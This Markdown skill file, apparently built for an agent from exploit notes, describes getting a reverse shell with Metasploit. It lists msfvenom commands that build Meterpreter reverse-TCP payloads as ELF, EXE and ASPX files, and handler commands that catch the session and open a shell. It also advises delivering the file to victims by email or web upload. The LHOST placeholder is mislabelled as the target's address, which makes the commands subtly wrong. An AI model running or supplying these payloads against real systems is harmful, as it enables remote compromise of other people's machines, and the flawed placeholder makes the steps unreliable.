---
id: challenge-reverse-shell-with-metasploit-1e25a2
name: reverse shell with metasploit
description: After that, we need to send the generated malicious file to target machine somehow such as below: Send email with this file. Upload this file to target web server. Then a user in target machine executes this file, we may be able to get a shell of target system.
category: pwn
triggers: [reverse shell with metasploit, general, unknown, reverse, shell, metasploit]
tools: [file]
artifacts: [.elf]
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: jesusgavancho-exploit-notes-dec1ae98e0b3
source_type: challenge
version: 1.0.0
level: technique
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# reverse shell with metasploit

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-exploit-notes-dec1ae98e0b3.json` (`TECH-E48D08681747DBA2`)
**Source validation:** `imported`

## When to use

- reverse shell with metasploit
- general
- Unknown

## Steps

### 1. Documented command 1

Run the documented command 1 and inspect its output.

```bash
# Linux
msfvenom -p linux/x86/meterpreter/reverse_tcp LHOST={target_ip} LPORT=4444 -f elf -o shell.elf
msfvenom -p linux/x64/meterpreter/reverse_tcp LHOST={target_ip} LPORT=4444 -f elf -o shell.elf

# Windows
msfvenom -p windows/x86/meterpreter/reverse_tcp LHOST={target_ip} LPORT=4444 -f exe -o shell.exe
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST={target_ip} LPORT=4444 -f exe -o shell.exe

msfvenom -p windows/meterpreter/reverse_tcp LHOST={target_ip} LPORT=4444 -f aspx -o shell.aspx
```

### 2. Documented command 2

Run the documented command 2 and inspect its output.

```bash
msfconsole
msf> use exploit/multi/handler

# Linux
msf> set payload linux/x86/meterpreter/reverse_tcp
# Windows
msf> set payload windows/meterpreter/reverse_tcp
# or
msf> set payload windows/x64/meterpreter/reverse_tcp

msf> set lhost {target_ip}
msf> set lport 4444
msf> run
meterpreter> shell
```

## Placeholders to review

`LHOST`, `LPORT`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
